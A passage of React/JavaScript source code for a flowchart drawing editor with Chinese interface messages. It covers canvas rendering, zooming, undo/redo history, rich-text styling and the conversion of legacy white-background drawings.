        Number(scene.baseImageX) || 0,
        Number(scene.baseImageY) || 0,
        Number(scene.baseImageW) || canvasW,
        Number(scene.baseImageH) || canvasH,
      )
    }
    const gridPattern = ctx.createPattern(ensureGridCanvas(), 'repeat')
    if (gridPattern) {
      ctx.fillStyle = gridPattern
      ctx.fillRect(0, 0, canvasW, canvasH)
    }
    const nodeMap = new Map(scene.nodes.map(node => [node.id, node]))
    const edgeGeometry = new Map()
    const drawArrowPolyline = (points, color, width = 2.6, dashed = false) => {
      if (!points || points.length < 2) return
      ctx.save()
      ctx.strokeStyle = color
      ctx.fillStyle = color
      ctx.lineWidth = width
      ctx.lineCap = 'round'
      ctx.lineJoin = 'round'
      if (dashed) ctx.setLineDash([8, 6])
      ctx.beginPath()
      ctx.moveTo(points[0].x, points[0].y)
      for (let i = 1; i < points.length; i += 1) ctx.lineTo(points[i].x, points[i].y)
      ctx.stroke()
      const last = points[points.length - 1]
      const prev = points[points.length - 2]
      const angle = Math.atan2(last.y - prev.y, last.x - prev.x)
      const head = Math.max(12, width * 5)
      ctx.setLineDash([])
      ctx.beginPath()
      ctx.moveTo(last.x, last.y)
      ctx.lineTo(last.x - head * Math.cos(angle - 0.48), last.y - head * Math.sin(angle - 0.48))
      ctx.moveTo(last.x, last.y)
      ctx.lineTo(last.x - head * Math.cos(angle + 0.48), last.y - head * Math.sin(angle + 0.48))
      ctx.stroke()
      ctx.restore()
    }
    for (const edge of scene.edges) {
      const geometry = flowEdgeGeometry(edge, nodeMap)
      if (!geometry) continue
      edgeGeometry.set(edge.id, geometry)
      const edgeColor = edge.color || DRAWING_DEFAULT_COLOR
      drawArrowPolyline(geometry.points, edgeColor, 2.6)
      const edgeRuns = flowEdgeRuns(edge)
      if (flowRunsPlainText(edgeRuns).trim()) {
        const mid = flowPolylineMidpoint(geometry.points)
        const edgeFontSize = clampFlowFontSize(edge.fontSize, FLOW_EDGE_FONT_SIZE)
        const edgeTextColor = edge.textColor || edgeColor
        const layout = flowLayoutRichText(ctx, edgeRuns, { wrap: false, baseFontSize: edgeFontSize, baseColor: edgeTextColor })
        const boxHeight = Math.max(20, layout.height + 4)
        const textWidth = layout.width
        ctx.save()
        ctx.fillStyle = '#050b12'
        ctx.fillRect(mid.x - textWidth / 2 - 6, mid.y - boxHeight / 2, textWidth + 12, boxHeight)
        flowDrawRichText(ctx, layout, { centerX: mid.x, startY: mid.y - layout.height / 2, align: 'center' })
        ctx.restore()
      }
    }
    for (const node of scene.nodes) {
      const nodeColor = node.color || DRAWING_DEFAULT_COLOR
      const nodeFontSize = clampFlowFontSize(node.fontSize, node.type === 'text' ? FLOW_TEXT_FONT_SIZE : 18)
      if (node.type === 'text') {
        ctx.save()
        const layout = flowLayoutRichText(ctx, flowNodeRuns(node), {
          wrap: false,
          baseFontSize: nodeFontSize,
          baseColor: node.textColor || nodeColor,
        })
        flowDrawRichText(ctx, layout, { centerX: node.x, startY: node.y, align: 'left' })
        ctx.restore()
        continue
      }
      ctx.save()
      traceFlowShape(ctx, node)
      ctx.fillStyle = drawingRgba(nodeColor, 0.14)
      ctx.fill()
      ctx.strokeStyle = nodeColor
      ctx.lineWidth = 2.6
      ctx.lineJoin = 'round'
      ctx.stroke()
      if (node.type === 'node_database') {
        const ry = Math.min(18, node.h * 0.18)
        ctx.beginPath()
        ctx.ellipse(node.x + node.w / 2, node.y + ry, node.w / 2, ry, 0, 0, Math.PI * 2)
        ctx.stroke()
      }
      const layout = flowLayoutRichText(ctx, flowNodeRuns(node), {
        wrap: true,
        maxWidth: Math.max(30, node.w - 26),
        baseFontSize: nodeFontSize,
        baseColor: node.textColor || nodeColor,
      })
      flowDrawRichText(ctx, layout, {
        centerX: node.x + node.w / 2,
        startY: node.y + node.h / 2 - layout.height / 2,
        align: 'center',
      })
      ctx.restore()
    }
    const drawStroke = (stroke) => {
      if (!stroke?.points?.length) return
      ctx.save()
      ctx.strokeStyle = stroke.color || DRAWING_DEFAULT_COLOR
      ctx.lineWidth = Number(stroke.width) || 4
      ctx.lineCap = 'round'
      ctx.lineJoin = 'round'
      ctx.beginPath()
      stroke.points.forEach((pt, index) => {
        if (index === 0) ctx.moveTo(pt[0], pt[1])
        else ctx.lineTo(pt[0], pt[1])
      })
      ctx.stroke()
      ctx.restore()
    }
    for (const stroke of scene.strokes) drawStroke(stroke)
    if (currentStrokeRef.current) drawStroke(currentStrokeRef.current)
    const selected = selectionRef.current
    if (selected?.type === 'node') {
      const node = nodeMap.get(selected.id)
      if (node) {
        ctx.save()
        const selectionPad = 7 * uiScale
        ctx.strokeStyle = '#5fe7ff'
        ctx.lineWidth = Math.max(1, 1.8 * uiScale)
        ctx.setLineDash([7 * uiScale, 5 * uiScale])
        ctx.strokeRect(node.x - selectionPad, node.y - selectionPad, node.w + selectionPad * 2, node.h + selectionPad * 2)
        ctx.restore()
        if (toolRef.current === 'select') {
          ctx.save()
          for (const side of ['left', 'right', 'top', 'bottom']) {
            const anchor = flowSideAnchor(node, side)
            ctx.beginPath()
            ctx.arc(anchor.x, anchor.y, 7.5 * uiScale, 0, Math.PI * 2)
            ctx.fillStyle = '#5fe7ff'
            ctx.fill()
            ctx.strokeStyle = '#04101a'
            ctx.lineWidth = 2 * uiScale
            ctx.stroke()
          }
          const resizeSize = 14 * uiScale
          ctx.fillStyle = '#ffd166'
          ctx.fillRect(node.x + node.w - resizeSize / 2, node.y + node.h - resizeSize / 2, resizeSize, resizeSize)
          ctx.strokeStyle = '#04101a'
          ctx.lineWidth = 2 * uiScale
          ctx.strokeRect(node.x + node.w - resizeSize / 2, node.y + node.h - resizeSize / 2, resizeSize, resizeSize)
          ctx.restore()
        }
      }
    } else if (selected?.type === 'edge') {
      const geometry = edgeGeometry.get(selected.id)
      if (geometry) {
        ctx.save()
        ctx.strokeStyle = '#5fe7ff'
        ctx.lineWidth = 5 * uiScale
        ctx.setLineDash([8 * uiScale, 6 * uiScale])
        ctx.beginPath()
        ctx.moveTo(geometry.points[0].x, geometry.points[0].y)
        for (let i = 1; i < geometry.points.length; i += 1) ctx.lineTo(geometry.points[i].x, geometry.points[i].y)
        ctx.stroke()
        ctx.restore()
      }
    }
    if (edgeStartIdRef.current) {
      const node = nodeMap.get(edgeStartIdRef.current)
      if (node) {
        ctx.save()
        ctx.strokeStyle = '#ffd166'
        ctx.lineWidth = 2 * uiScale
        ctx.setLineDash([6 * uiScale, 4 * uiScale])
        const startPad = 8 * uiScale
        ctx.strokeRect(node.x - startPad, node.y - startPad, node.w + startPad * 2, node.h + startPad * 2)
        ctx.restore()
      }
    }
    if (connectRef.current.active) {
      const from = nodeMap.get(connectRef.current.fromId)
      if (from) {
        const start = flowSideAnchor(from, connectRef.current.fromSide)
        const target = connectRef.current.targetId ? nodeMap.get(connectRef.current.targetId) : null
        let points
        let targetSide = ''
        if (target) {
          targetSide = flowNearestSide(target, start)
          const end = flowSideAnchor(target, targetSide)
          points = flowOrthogonalPoints(start, connectRef.current.fromSide, end, targetSide)
        } else {
          const end = connectRef.current.pointer
          const startHorizontal = connectRef.current.fromSide === 'left' || connectRef.current.fromSide === 'right'
          points = flowDedupePoints(startHorizontal
            ? [start, { x: end.x, y: start.y }, end]
            : [start, { x: start.x, y: end.y }, end])
        }
        drawArrowPolyline(points, '#5fe7ff', 2.4, true)
        if (target) {
          ctx.save()
          ctx.strokeStyle = '#8bffb5'
          ctx.lineWidth = 2.2 * uiScale
          ctx.setLineDash([7 * uiScale, 4 * uiScale])
          const targetPad = 9 * uiScale
          ctx.strokeRect(target.x - targetPad, target.y - targetPad, target.w + targetPad * 2, target.h + targetPad * 2)
          ctx.restore()
        }
      }
    }
    ctx.restore()
  }, [ensureGridCanvas])

  useEffect(() => {
    renderScene()
  }, [tool, selection, renderScene])

  const centerCanvasView = useCallback(() => {
    const wrap = canvasWrapRef.current
    if (!wrap) return
    const left = Math.max(0, (wrap.scrollWidth - wrap.clientWidth) / 2)
    const top = Math.max(0, (wrap.scrollHeight - wrap.clientHeight) / 2)
    wrap.scrollLeft = left
    wrap.scrollTop = top
  }, [])

  const applyZoomAround = useCallback((nextZoom, clientX, clientY) => {
    const wrap = canvasWrapRef.current
    if (!wrap) return
    const oldZoom = zoomRef.current
    const targetZoom = Math.max(FLOW_MIN_ZOOM, Math.min(FLOW_MAX_ZOOM, nextZoom))
    if (Math.abs(targetZoom - oldZoom) < 0.001) return
    const rect = wrap.getBoundingClientRect()
    const offsetX = clientX - rect.left
    const offsetY = clientY - rect.top
    const stageX = wrap.scrollLeft + offsetX
    const stageY = wrap.scrollTop + offsetY
    zoomAnchorRef.current = {
      offsetX,
      offsetY,
      canvasX: (stageX - FLOW_CANVAS_MARGIN * oldZoom) / oldZoom,
      canvasY: (stageY - FLOW_CANVAS_MARGIN * oldZoom) / oldZoom,
    }
    zoomRef.current = targetZoom
    setZoom(targetZoom)
  }, [])

  const zoomFromCenter = useCallback((factor) => {
    const wrap = canvasWrapRef.current
    if (!wrap) return
    const rect = wrap.getBoundingClientRect()
    applyZoomAround(zoomRef.current * factor, rect.left + wrap.clientWidth / 2, rect.top + wrap.clientHeight / 2)
  }, [applyZoomAround])

  const resetZoom = useCallback(() => {
    zoomAnchorRef.current = null
    zoomRef.current = 1
    setZoom(1)
    requestAnimationFrame(() => requestAnimationFrame(centerCanvasView))
  }, [centerCanvasView])

  useEffect(() => {
    const anchor = zoomAnchorRef.current
    if (!anchor) return undefined
    const frame = requestAnimationFrame(() => {
      const wrap = canvasWrapRef.current
      if (!wrap) return
      const stageX = FLOW_CANVAS_MARGIN * zoom + anchor.canvasX * zoom
      const stageY = FLOW_CANVAS_MARGIN * zoom + anchor.canvasY * zoom
      wrap.scrollLeft = stageX - anchor.offsetX
      wrap.scrollTop = stageY - anchor.offsetY
      zoomAnchorRef.current = null
    })
    return () => cancelAnimationFrame(frame)
  }, [zoom])

  useEffect(() => {
    const wrap = canvasWrapRef.current
    if (!wrap) return undefined
    const onWheel = (event) => {
      const unit = event.deltaMode === 1 ? 16 : event.deltaMode === 2 ? wrap.clientHeight : 1
      if (event.shiftKey && !event.ctrlKey && !event.metaKey) {
        event.preventDefault()
        const horizontal = Math.abs(event.deltaX) > Math.abs(event.deltaY) ? event.deltaX : event.deltaY
        wrap.scrollLeft += horizontal * unit
        return
      }
      event.preventDefault()
      const delta = event.deltaY * unit
      const factor = Math.exp(-delta * 0.0015)
      applyZoomAround(zoomRef.current * factor, event.clientX, event.clientY)
    }
    wrap.addEventListener('wheel', onWheel, { passive: false })
    return () => wrap.removeEventListener('wheel', onWheel)
  }, [applyZoomAround])

  useEffect(() => {
    canvasSizeRef.current = canvasSize
    const canvas = canvasRef.current
    if (canvas && (canvas.width !== canvasSize.w || canvas.height !== canvasSize.h)) {
      canvas.width = canvasSize.w
      canvas.height = canvasSize.h
      gridCanvasRef.current = null
    }
    renderScene()
    if (pendingViewShiftRef.current) {
      requestAnimationFrame(() => {
        const latest = pendingViewShiftRef.current
        const wrap = canvasWrapRef.current
        if (wrap && latest) {
          wrap.scrollLeft += latest.dx
          wrap.scrollTop += latest.dy
        }
        pendingViewShiftRef.current = null
      })
    }
  }, [canvasSize, renderScene])

  const markDirty = useCallback(() => {
    changeVersionRef.current += 1
    if (!hasChangesRef.current) {
      hasChangesRef.current = true
      setDirty(true)
    }
  }, [])

  const syncFutureFontFromScene = useCallback((scene) => {
    setFutureFontSize(clampFlowFontSize(scene?.futureTextFontSize, FLOW_TEXT_FONT_SIZE))
    setApplyFutureFont(scene?.futureTextFontEnabled === true)
  }, [])

  const measureFlowTextNode = useCallback((node) => {
    if (!node || node.type !== 'text') return
    const ctx = canvasRef.current?.getContext('2d')
    if (!ctx) return
    const size = clampFlowFontSize(node.fontSize, FLOW_TEXT_FONT_SIZE)
    const layout = flowLayoutRichText(ctx, flowNodeRuns(node), {
      wrap: false,
      baseFontSize: size,
      baseColor: node.textColor || node.color || DRAWING_DEFAULT_COLOR,
    })
    node.w = Math.ceil(Math.max(40, layout.width)) + 8
    node.h = Math.ceil(layout.height) + 4
  }, [])

  const ensureCanvasArea = useCallback((minX, minY, maxX, maxY) => {
    const size = canvasSizeRef.current
    let addLeft = 0
    let addTop = 0
    let addRight = 0
    let addBottom = 0
    if (minX < 0) addLeft = Math.max(1, Math.ceil((-minX) / FLOW_CANVAS_W)) * FLOW_CANVAS_W
    if (minY < 0) addTop = Math.max(1, Math.ceil((-minY) / FLOW_CANVAS_H)) * FLOW_CANVAS_H
    if (maxX > size.w) addRight = Math.max(1, Math.ceil((maxX - size.w) / FLOW_CANVAS_W)) * FLOW_CANVAS_W
    if (maxY > size.h) addBottom = Math.max(1, Math.ceil((maxY - size.h) / FLOW_CANVAS_H)) * FLOW_CANVAS_H
    if (!addLeft && !addTop && !addRight && !addBottom) {
      return { addLeft: 0, addTop: 0, addRight: 0, addBottom: 0, width: size.w, height: size.h, expanded: false }
    }
    const scene = sceneRef.current
    if (addLeft || addTop) {
      for (const node of scene.nodes) {
        node.x += addLeft
        node.y += addTop
      }
      for (const stroke of scene.strokes) {
        stroke.points = stroke.points.map(point => [point[0] + addLeft, point[1] + addTop])
      }
      if (scene.baseImage) {
        scene.baseImageX = (Number(scene.baseImageX) || 0) + addLeft
        scene.baseImageY = (Number(scene.baseImageY) || 0) + addTop
      }
    }
    const next = { w: size.w + addLeft + addRight, h: size.h + addTop + addBottom }
    scene.canvas = next
    canvasSizeRef.current = next
    gridCanvasRef.current = null
    setCanvasSize(next)
    if (addLeft || addTop) {
      const previous = pendingViewShiftRef.current || { dx: 0, dy: 0, canvasDx: 0, canvasDy: 0 }
      pendingViewShiftRef.current = {
        dx: previous.dx + addLeft * (zoomRef.current || 1),
        dy: previous.dy + addTop * (zoomRef.current || 1),
        canvasDx: (previous.canvasDx || 0) + addLeft,
        canvasDy: (previous.canvasDy || 0) + addTop,
      }
    }
    return { addLeft, addTop, addRight, addBottom, width: next.w, height: next.h, expanded: true }
  }, [])

  const bumpHistory = useCallback(() => {
    setHistoryTick(value => value + 1)
  }, [])

  const pushHistory = useCallback(() => {
    const history = historyRef.current
    history.past.push(JSON.stringify(sceneRef.current))
    if (history.past.length > 60) history.past.shift()
    history.future = []
    bumpHistory()
  }, [bumpHistory])

  const loadSceneSnapshot = useCallback((raw) => {
    let parsed
    try { parsed = JSON.parse(raw) } catch { return }
    sceneRef.current = normalizeFlowScene(parsed)
    syncFutureFontFromScene(sceneRef.current)
    const nextCanvas = { ...sceneRef.current.canvas }
    canvasSizeRef.current = nextCanvas
    gridCanvasRef.current = null
    setCanvasSize(nextCanvas)
    pendingViewShiftRef.current = null
    selectionRef.current = null
    setSelection(null)
    setInlineEdit(null)
    edgeStartIdRef.current = ''
    setEdgeStartId('')
    currentStrokeRef.current = null
    dragRef.current = { active: false, id: '', offsetX: 0, offsetY: 0, historyPushed: false }
    resizeRef.current = { active: false, id: '', startX: 0, startY: 0, w: 0, h: 0, historyPushed: false }
    connectRef.current = { active: false, fromId: '', fromSide: 'right', targetId: '', pointer: { x: 0, y: 0 } }
    baseImageObjRef.current = null
    const baseImage = sceneRef.current.baseImage
    if (baseImage) {
      const image = new Image()
      image.onload = () => {
        baseImageObjRef.current = image
        renderScene()
      }
      image.src = baseImage
    }
    renderScene()
  }, [renderScene, syncFutureFontFromScene])

  const undo = useCallback(() => {
    const history = historyRef.current
    if (!history.past.length) {
      setMessage('没有可撤销的操作')
      return
    }
    history.future.push(JSON.stringify(sceneRef.current))
    const snapshot = history.past.pop()
    loadSceneSnapshot(snapshot)
    markDirty()
    bumpHistory()
    setMessage('已撤销')
  }, [loadSceneSnapshot, markDirty, bumpHistory])

  const redo = useCallback(() => {
    const history = historyRef.current
    if (!history.future.length) {
      setMessage('没有可重做的操作')
      return
    }
    history.past.push(JSON.stringify(sceneRef.current))
    if (history.past.length > 60) history.past.shift()
    const snapshot = history.future.pop()
    loadSceneSnapshot(snapshot)
    markDirty()
    bumpHistory()
    setMessage('已重做')
  }, [loadSceneSnapshot, markDirty, bumpHistory])

  const applySelection = useCallback((next) => {
    selectionRef.current = next
    setSelection(next)
    renderScene()
  }, [renderScene])

  const flowFontTarget = useCallback(() => {
    const selected = selectionRef.current
    if (!selected) return null
    const scene = sceneRef.current
    if (selected.type === 'node') {
      const node = scene.nodes.find(item => item.id === selected.id)
      if (!node) return null
      return {
        type: 'node',
        item: node,
        size: clampFlowFontSize(node.fontSize, node.type === 'text' ? FLOW_TEXT_FONT_SIZE : 18),
        label: node.type === 'text' ? '文字' : '节点文字',
      }
    }
    if (selected.type === 'edge') {
      const edge = scene.edges.find(item => item.id === selected.id)
      if (!edge) return null
      return {
        type: 'edge',
        item: edge,
        size: clampFlowFontSize(edge.fontSize, FLOW_EDGE_FONT_SIZE),
        label: '连线标签',
      }
    }
    return null
  }, [])

  const inlineBaseStyle = (edit = inlineEdit) => ({
    fontSize: clampFlowFontSize(edit?.fontSize, FLOW_TEXT_FONT_SIZE),
    color: flowSafeColor(edit?.textColor, flowSafeColor(edit?.color, DRAWING_DEFAULT_COLOR)),
  })

  const captureInlineEditorRuns = () => {
    const editor = inlineEditorRef.current
    if (!editor) return inlineRunsRef.current
    const runs = flowParseEditorRuns(editor)
    inlineRunsRef.current = runs
    return runs
  }

  const updateInlineSelectionInfo = (runs = inlineRunsRef.current, selection = inlineSelectionRef.current, edit = inlineEdit) => {
    if (!edit) {
      setInlineSelectionInfo(null)
      return null
    }
    const info = flowBuildSelectionInfo(runs, selection, inlineBaseStyle(edit))
    setInlineSelectionInfo(prev => (
      prev && prev.start === info.start && prev.end === info.end && prev.length === info.length &&
      prev.text === info.text && prev.fontSize === info.fontSize && prev.color === info.color && prev.background === info.background
        ? prev
        : info
    ))
    return info
  }

  const captureInlineSelection = () => {
    const editor = inlineEditorRef.current
    if (!editor) return inlineSelectionRef.current
    const selection = flowSelectionOffsets(editor) || inlineSelectionRef.current
    inlineSelectionRef.current = selection
    updateInlineSelectionInfo(inlineRunsRef.current, selection)
    return selection
  }

  const refreshInlineEditorRuns = (runs, selection, patch = {}) => {
    if (!inlineEdit) return
    const nextEdit = { ...inlineEdit, ...patch }
    const base = inlineBaseStyle(nextEdit)
    const normalized = flowNormalizeRuns(runs)
    const nextSelection = selection ? { start: selection.start, end: selection.end } : inlineSelectionRef.current
    inlineRunsRef.current = normalized
    inlineSelectionRef.current = nextSelection
    setInlineSelectionInfo(flowBuildSelectionInfo(normalized, nextSelection, base))
    setInlineEdit(prev => prev ? {
      ...prev,
      ...patch,
      html: flowRunsHtml(normalized, base),
      version: (prev.version || 0) + 1,
      restoreSelection: { ...nextSelection },
      selectAll: false,
    } : prev)
  }

  const changeFlowFontSize = useCallback((rawSize) => {
    const target = flowFontTarget()
    const edit = inlineEdit
    const inlineRange = inlineSelectionRef.current || { start: 0, end: 0 }
    const partialInline = Boolean(edit && inlineRange.end > inlineRange.start)
    let current = target?.size
    if (edit) {
      const base = inlineBaseStyle(edit)
      current = partialInline
        ? flowBuildSelectionInfo(inlineRunsRef.current, inlineRange, base).fontSize
        : base.fontSize
    } else if (current === undefined) {
      current = applyFutureFont ? futureFontSize : clampFlowFontSize(fontSize, FLOW_TEXT_FONT_SIZE)
    }
    if (!edit && !target && !applyFutureFont && tool !== 'text') return
    const nextSize = clampFlowFontSize(rawSize, current)
    if (edit) {
      const runs = captureInlineEditorRuns()
      const whole = !partialInline
      const nextRuns = flowApplyRunsStyle(runs, inlineRange.start, inlineRange.end, { fontSize: nextSize }, whole)
      refreshInlineEditorRuns(nextRuns, inlineRange, whole ? { fontSize: nextSize } : {})
      if (applyFutureFont) {
        const scene = sceneRef.current
        scene.futureTextFontSize = nextSize
        scene.futureTextFontEnabled = true
        setFutureFontSize(nextSize)
        forceFontUi(value => value + 1)
      }
      return
    }
    const scene = sceneRef.current
    const targetNeedsUpdate = Boolean(target && target.size !== nextSize)
    const futureNeedsUpdate = Boolean(applyFutureFont && (
      futureFontSize !== nextSize ||
      scene.futureTextFontSize !== nextSize ||
      scene.futureTextFontEnabled !== true
    ))
    if (targetNeedsUpdate || futureNeedsUpdate) pushHistory()
    if (targetNeedsUpdate) {
      const previousSize = target.size
      target.item.fontSize = nextSize
      if (Array.isArray(target.item.richText)) {
        const ratio = previousSize > 0 ? nextSize / previousSize : 1
        target.item.richText = flowNormalizeRuns(target.item.richText.map(run => (
          run.fontSize !== undefined ? { ...run, fontSize: clampFlowFontSize(run.fontSize * ratio, nextSize) } : run
        )), target.type === 'node' ? target.item.text : target.item.label)
        if (!flowRunsHaveStyles(target.item.richText)) delete target.item.richText
      }
      if (target.type === 'node' && target.item.type === 'text') measureFlowTextNode(target.item)
    }
    if (applyFutureFont) {
      scene.futureTextFontSize = nextSize
      scene.futureTextFontEnabled = true
      setFutureFontSize(nextSize)
    } else if (!target && tool === 'text') {
      setFontSize(nextSize)
    }
    if (targetNeedsUpdate || futureNeedsUpdate) {
      markDirty()
      renderScene()
      forceFontUi(value => value + 1)
    }
  }, [applyFutureFont, flowFontTarget, fontSize, futureFontSize, inlineEdit, markDirty, measureFlowTextNode, pushHistory, renderScene, tool])

  const adjustFlowFontSize = useCallback((delta) => {
    const target = flowFontTarget()
    const edit = inlineEdit
    const selection = inlineSelectionRef.current || { start: 0, end: 0 }
    let current
    if (edit) {
      const base = inlineBaseStyle(edit)
      current = selection.end > selection.start
        ? flowBuildSelectionInfo(inlineRunsRef.current, selection, base).fontSize
        : base.fontSize
    } else {
      current = target?.size ?? (applyFutureFont ? futureFontSize : clampFlowFontSize(fontSize, FLOW_TEXT_FONT_SIZE))
    }
    changeFlowFontSize(current + delta)
  }, [applyFutureFont, changeFlowFontSize, flowFontTarget, fontSize, futureFontSize, inlineEdit])

  const changeFlowTextColor = useCallback((rawColor) => {
    const color = rawColor ? (flowSafeColor(rawColor, '') || null) : null
    const edit = inlineEdit
    if (edit) {
      const runs = captureInlineEditorRuns()
      const selection = inlineSelectionRef.current || { start: 0, end: 0 }
      if (selection.end > selection.start) {
        const nextRuns = flowApplyRunsStyle(runs, selection.start, selection.end, { color }, false)
        refreshInlineEditorRuns(nextRuns, selection)
      } else {
        const nextRuns = flowNormalizeRuns(runs).map(run => {
          const next = { ...run }
          delete next.color
          return next
        })
        refreshInlineEditorRuns(nextRuns, selection, { textColor: color || flowSafeColor(edit.color, DRAWING_DEFAULT_COLOR) })
      }
      return
    }
    const target = flowFontTarget()
    if (!target) return
    pushHistory()
    target.item.textColor = color || undefined
    if (Array.isArray(target.item.richText)) {
      target.item.richText = flowNormalizeRuns(target.item.richText.map(run => {
        const next = { ...run }
        delete next.color
        return next
      }), target.type === 'node' ? target.item.text : target.item.label)
      if (!flowRunsHaveStyles(target.item.richText)) delete target.item.richText
    }
    markDirty()
    renderScene()
    forceFontUi(value => value + 1)
  }, [flowFontTarget, inlineEdit, markDirty, pushHistory, renderScene])

  const applyFlowHighlight = useCallback((rawColor) => {
    const background = rawColor ? (flowNormalizeHighlight(rawColor) || null) : null
    const edit = inlineEdit
    if (edit) {
      const runs = captureInlineEditorRuns()
      const selection = inlineSelectionRef.current || { start: 0, end: 0 }
      let nextRuns
      if (selection.end > selection.start) {
        nextRuns = flowApplyRunsStyle(runs, selection.start, selection.end, { background }, false)
      } else if (background) {
        nextRuns = flowApplyRunsStyle(runs, 0, flowRunsPlainText(runs).length, { background }, true)
      } else {
        nextRuns = flowNormalizeRuns(runs).map(run => {
          const next = { ...run }
          delete next.background
          return next
        })
      }
      refreshInlineEditorRuns(nextRuns, selection)
      return
    }
    const target = flowFontTarget()
    if (!target) return
    const plain = target.type === 'node' ? String(target.item.text || '') : String(target.item.label || '')
    if (!plain) return
    pushHistory()
    let runs = target.type === 'node' ? flowNodeRuns(target.item) : flowEdgeRuns(target.item)
    if (!runs.length) runs = flowNormalizeRuns([], plain)
    if (background) {
      runs = flowApplyRunsStyle(runs, 0, flowRunsPlainText(runs).length, { background }, true)
    } else {
      runs = flowNormalizeRuns(runs).map(run => {
        const next = { ...run }
        delete next.background
        return next
      })
    }
    const compact = flowCompactRichText(runs, plain)
    if (compact) target.item.richText = compact
    else delete target.item.richText
    markDirty()
    renderScene()
    forceFontUi(value => value + 1)
  }, [flowFontTarget, inlineEdit, markDirty, pushHistory, renderScene])

  const toggleFutureFont = useCallback((checked) => {
    const scene = sceneRef.current
    const enabled = Boolean(checked)
    if (enabled) {
      const target = flowFontTarget()
      const selection = inlineSelectionRef.current || { start: 0, end: 0 }
      const inlineSize = inlineEdit
        ? (selection.end > selection.start
          ? flowBuildSelectionInfo(inlineRunsRef.current, selection, inlineBaseStyle()).fontSize
          : inlineBaseStyle().fontSize)
        : null
      const base = inlineSize ?? target?.size ?? (tool === 'text' ? clampFlowFontSize(fontSize, FLOW_TEXT_FONT_SIZE) : futureFontSize)
      pushHistory()
      scene.futureTextFontEnabled = true
      scene.futureTextFontSize = base
      setApplyFutureFont(true)
      setFutureFontSize(base)
    } else {
      if (!applyFutureFont && scene.futureTextFontEnabled === false) return
      pushHistory()
      scene.futureTextFontEnabled = false
      setApplyFutureFont(false)
    }
    markDirty()
    forceFontUi(value => value + 1)
    if (inlineEdit) {
      const selection = { ...(inlineSelectionRef.current || { start: 0, end: 0 }) }
      requestAnimationFrame(() => {
        const editor = inlineEditorRef.current
        if (!editor) return
        editor.focus()
        flowSetSelectionOffsets(editor, selection.start, selection.end)
      })
    }
  }, [applyFutureFont, flowFontTarget, fontSize, futureFontSize, inlineEdit, markDirty, pushHistory, tool])

  const hitFlowNode = useCallback((point) => {
    const nodes = sceneRef.current.nodes
    for (let i = nodes.length - 1; i >= 0; i -= 1) {
      const node = nodes[i]
      if (point.x >= node.x && point.x <= node.x + node.w && point.y >= node.y && point.y <= node.y + node.h) return node
    }
    return null
  }, [])

  const hitFlowEdge = useCallback((point) => {
    const scene = sceneRef.current
    const nodeMap = new Map(scene.nodes.map(node => [node.id, node]))
    for (let i = scene.edges.length - 1; i >= 0; i -= 1) {
      const edge = scene.edges[i]
      const geometry = flowEdgeGeometry(edge, nodeMap)
      if (!geometry) continue
      for (let j = 1; j < geometry.points.length; j += 1) {
        if (flowPointSegmentDistance(point.x, point.y, geometry.points[j - 1].x, geometry.points[j - 1].y, geometry.points[j].x, geometry.points[j].y) <= 10 / (zoomRef.current || 1)) return edge
      }
    }
    return null
  }, [])

  const selectDrawing = useCallback((item) => {
    if (!item) return
    selectedIdRef.current = item.id
    titleRef.current = item.title || ''
    setTool('select')
    drawingImageRef.current = item.image || ''
    historyRef.current = { past: [], future: [] }
    setHistoryTick(value => value + 1)
    zoomAnchorRef.current = null
    zoomRef.current = 1
    setZoom(1)
    setSelectedId(item.id)
    setTitle(item.title || '')
    selectionRef.current = null
    setSelection(null)
    edgeStartIdRef.current = ''
    setEdgeStartId('')
    setInlineEdit(null)
    currentStrokeRef.current = null
    dragRef.current = { active: false, id: '', offsetX: 0, offsetY: 0, historyPushed: false }
    resizeRef.current = { active: false, id: '', startX: 0, startY: 0, w: 0, h: 0, historyPushed: false }
    connectRef.current = { active: false, fromId: '', fromSide: 'right', targetId: '', pointer: { x: 0, y: 0 } }
    hasChangesRef.current = false
    changeVersionRef.current = 0
    setDirty(false)
    setMessage('')
    const rawScene = item.scene && typeof item.scene === 'object' && Object.keys(item.scene).length ? item.scene : null
    if (rawScene) {
      sceneRef.current = normalizeFlowScene(rawScene)
      syncFutureFontFromScene(sceneRef.current)
      const nextCanvas = { ...sceneRef.current.canvas }
      canvasSizeRef.current = nextCanvas
      gridCanvasRef.current = null
      setCanvasSize(nextCanvas)
      pendingViewShiftRef.current = null
      baseImageObjRef.current = null
      if (sceneRef.current.baseImage) {
        const image = new Image()
        image.onload = () => {
          if (selectedIdRef.current !== item.id) return
          baseImageObjRef.current = image
          renderScene()
        }
        image.src = sceneRef.current.baseImage
      } else {
        baseImageObjRef.current = null
        renderScene()
      }
      requestAnimationFrame(centerCanvasView)
      return
    }
    sceneRef.current = createFlowScene()
    syncFutureFontFromScene(sceneRef.current)
    const blankCanvas = { ...sceneRef.current.canvas }
    canvasSizeRef.current = blankCanvas
    gridCanvasRef.current = null
    setCanvasSize(blankCanvas)
    pendingViewShiftRef.current = null
    baseImageObjRef.current = null
    renderScene()
    if (item.image) {
      const legacy = new Image()
      legacy.onload = () => {
        if (selectedIdRef.current !== item.id) return
        const offscreen = document.createElement('canvas')
        offscreen.width = FLOW_CANVAS_W
        offscreen.height = FLOW_CANVAS_H
        const offCtx = offscreen.getContext('2d')
        offCtx.fillStyle = DRAWING_BG
        offCtx.fillRect(0, 0, FLOW_CANVAS_W, FLOW_CANVAS_H)
        offCtx.drawImage(legacy, 0, 0, FLOW_CANVAS_W, FLOW_CANVAS_H)
        try {
          const pixels = offCtx.getImageData(0, 0, FLOW_CANVAS_W, FLOW_CANVAS_H)
          const data = pixels.data
          if (data[0] > 240 && data[1] > 240 && data[2] > 240) {
            for (let i = 0; i < data.length; i += 4) {
              if (data[i] > 242 && data[i + 1] > 242 && data[i + 2] > 242) {
                data[i] = 0
                data[i + 1] = 0
                data[i + 2] = 0
                data[i + 3] = 255
              }
            }
            offCtx.putImageData(pixels, 0, 0)
          }
        } catch { /* keep rendered image */ }
        const migrated = offscreen.toDataURL('image/png')
        sceneRef.current.baseImage = migrated
        const image = new Image()
        image.onload = () => {
          if (selectedIdRef.current !== item.id) return
          baseImageObjRef.current = image
          renderScene()
        }
        image.src = migrated
        changeVersionRef.current += 1
        hasChangesRef.current = true
        setDirty(true)
        setMessage('旧版白底绘图已转换为黑底，等待自动保存')
      }
      legacy.src = item.image
    }
    requestAnimationFrame(centerCanvasView)
  }, [renderScene, centerCanvasView, syncFutureFontFromScene])

  const saveDrawingNow = useCallback(async (quiet = false) => {
